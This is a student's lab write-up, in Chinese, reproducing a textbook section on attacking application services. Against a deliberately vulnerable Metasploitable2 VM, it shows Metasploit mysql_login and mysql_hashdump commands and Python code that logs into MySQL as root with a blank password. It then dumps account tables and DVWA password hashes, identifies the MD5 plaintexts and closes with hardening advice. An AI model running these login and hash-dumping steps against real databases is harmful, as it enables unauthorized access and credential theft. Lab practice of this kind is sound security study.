---
title: 课本 7.4：用 Metasploit 打应用服务，我在 Metasploitable2 上重走了一遍
date: 2026-12-01
updated: 2026-12-02
category: 渗透测试
tags: [Metasploit, MySQL, 弱口令, Metasploitable2]
excerpt: 课本第 7 章 7.4 讲的是使用 Metasploit 对应用程序的攻击。手头没有 Kali，我就在 Metasploitable2 的 MySQL 上把同一条攻击路径走了一遍：先验空口令，再拖 mysql.user，最后拿到业务库。
---

实验目的：复现课本 P170 7.4「使用 Metasploit 对应用程序的攻击」所讲的攻击路径。

系统环境：Windows 物理机 + VMware；Metasploitable2 靶机 192.168.110.129，MySQL 5.0.51 默认监听 3306

实验工具：Metasploit（课本路线，本机未装）、Python 3 + pymysql（等价复现）

## 实施细节


1、先看课本那一节讲什么。第 7 章是渗透攻击，7.4 是使用 Metasploit 对应用程序的攻击，对应数据库、Web 这类应用层服务，不是打操作系统。

2、本机没有 Kali，msf 也没装，所以没照着敲 msfconsole。但这一节要讲的东西和工具无关：服务暴露、账号是空的、权限给到顶。下面用靶机的 MySQL 把这条路径完整走一遍。

3、先看靶机。3306 对全网监听，root 账号空口令，这三件事凑在一起就是课本那节的标准靶子。

```text
3306/tcp  open  mysql  MySQL 5.0.51a-3ubuntu5
```

4、连上去第一件事是读握手包，服务端会主动报版本。

```python
import socket
s = socket.socket(); s.settimeout(4)
s.connect(('192.168.110.129', 3306))
print(s.recv(64)[4:24])
```

输出：

```text
b'5.0.51a-3ubuntu'
```

分析：版本号直接写在握手包里，和 FTP 的 banner 一个道理。

5、课本用的两个模块，一个验账号，一个拖哈希。写在这里备查。

```bash
msfconsole
use auxiliary/scanner/mysql/mysql_login
set RHOSTS 192.168.110.129
set USERNAME root
set BLANK_PASSWORDS true
run
```

```bash
use auxiliary/scanner/mysql/mysql_hashdump
set RHOSTS 192.168.110.129
set USERNAME root
set PASSWORD ""
run
```

分析：mysql_login 只做一件事，拿字典一个个试，BLANK_PASSWORDS true 表示先试空口令，很多靶场和真实老系统都卡在这一步就进去了。mysql_hashdump 是拿到权限后读 mysql.user，把口令哈希导出来。

6、没有 msf 时的手工版，同一个路径用 Python 走一遍，反而能看清每一步在做什么。

```python
import pymysql

conn = pymysql.connect(host='192.168.110.129', user='root', password='',
                       ssl_disabled=True, charset='utf8')
cur = conn.cursor()
cur.execute('select version(), user(), @@version_compile_os')
print(cur.fetchone())
```

输出：

```text
('5.0.51a-3ubuntu5', 'root@192.168.110.1', 'debian-linux-gnu')
```

分析：第一行就是 root，口令是空的。到这里攻击其实已经结束，课本那节的「对应用程序的攻击」，门槛往往就这么低。注意 pymysql 连 5.0 版本要加 ssl_disabled=True，不然会在 TLS 握手阶段报 WRONG_VERSION_NUMBER。

7、接着读账号表。

```python
cur.execute('select user, host, password from mysql.user')
for row in cur.fetchall():
    print(row)
```

输出：

```text
('debian-sys-maint', '%', '')
('root', '%', '')
('guest', '%', '')
```

分析：三个账号全空口令，host 还是 %，意思是任何地址都能连。guest 这种匿名账号留着，等于给扫描器发邀请函。

8、再往下就是正常的拖库。

```python
cur.execute('show databases')
print([r[0] for r in cur.fetchall()])
```

输出：

```text
['information_schema', 'dvwa', 'metasploit', 'mysql', 'owasp10', 'tikiwiki', 'tikiwiki195']
```

```python
cur.execute('select user, password from dvwa.users')
for row in cur.fetchall():
    print(row)
```

输出：

```text
('admin',   '5f4dcc3b5aa765d61d8327deb882cf99')
('gordonb', 'e99a18c428cb38d5f260853678922e03')
('1337',    '8d3533d75ae2c3966d7e0d4fcc69216b')
('pablo',   '0d107d09f5bbe40cade3de5c71e9e9b7')
('smithy',  '5f4dcc3b5aa765d61d8327deb882cf99')
```

分析：5f4dcc3b5aa765d61d8327deb882cf99 是 password 的 MD5，e99a18c 开头那个是 abc123。这些哈希是 2008 年的老站遗物，反查一次就出明文，不加盐的哈希等于明文。

9、这条链真正的意思是三件事。应用层服务也是入口，打操作系统要挑漏洞，打应用服务很多时候只要一个空口令，成本低一个量级；一个账号的口令强度决定整个库的暴露面，拿到 root 之后 mysql.user 就是公开的，接着是业务库、业务数据，中间没有门槛；metasploit 只是把这两步包成了模块，理解之后没有 msf 也能做。

10、怎么修。root 空口令就用 SET PASSWORD FOR root@localhost = PASSWORD('强口令')；账号 host 是 % 的，改成只允许业务网段，其余 drop；匿名 guest 账号直接 DROP USER 'guest'@'%'；3306 不要对全网监听，bind-address 写 127.0.0.1，或者只放行应用服务器；业务账号只给具体库的 SELECT，别给 ALL。

11、补一句最小权限。mysql.user 只要能登录就能读，所以最小权限这条不只是防误操作，也是断掉哈希外泄这条路。

## 实验小结

7.4 我原本以为是讲某个高级漏洞利用，看完发现它讲的是常识：服务暴露、弱口令、权限过大。这三件事在靶场上很容易复现，在真实系统上也一样常见，只是没人愿意承认。

课本用 Metasploit 演示，是因为它把步骤包得整齐。换个工具走同样的路，理解反而更清楚。
